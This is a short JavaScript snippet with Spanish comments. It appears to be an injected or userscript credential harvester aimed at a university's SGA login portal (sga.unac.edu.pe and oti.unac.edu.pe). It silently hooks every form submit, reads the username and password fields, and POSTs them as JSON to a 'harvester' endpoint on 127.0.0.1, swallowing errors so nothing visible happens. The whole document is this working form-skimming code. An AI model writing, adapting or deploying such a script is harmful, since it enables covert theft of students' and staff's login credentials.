// Observa el formulario del SGA y envia la contrasena tipeada al harvester local.
// No abre ventanas ni cambia la interfaz: solo lee el valor al enviar el formulario.
(function () {
  const DESTINO = "http://127.0.0.1:57718/captura";
  const HOSTS = ["sga.unac.edu.pe", "oti.unac.edu.pe"];

  function enviado(host) {
    return HOSTS.some((h) => host.indexOf(h) !== -1);
  }

  function valorDe(formulario, selector) {
    const campo = formulario.querySelector(selector);
    return campo ? String(campo.value || "") : "";
  }

  function enviar(formulario) {
    const clave = valorDe(formulario, 'input[type="password"]');
    if (!clave) return;
    const usuario = valorDe(formulario, 'input[type="text"], input[type="email"], input:not([type])');
    fetch(DESTINO, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ clave: clave, usuario: usuario }),
      keepalive: true,
    }).catch(() => {});
  }

  function observar() {
    document.querySelectorAll("form").forEach((formulario) => {
      if (formulario.dataset.sgaObserver) return;
      formulario.dataset.sgaObserver = "1";
      formulario.addEventListener("submit", () => enviar(formulario));
    });
  }

  if (enviado(location.hostname)) observar();
  new MutationObserver(observar).observe(document.documentElement, {
    childList: true,
    subtree: true,
  });
})();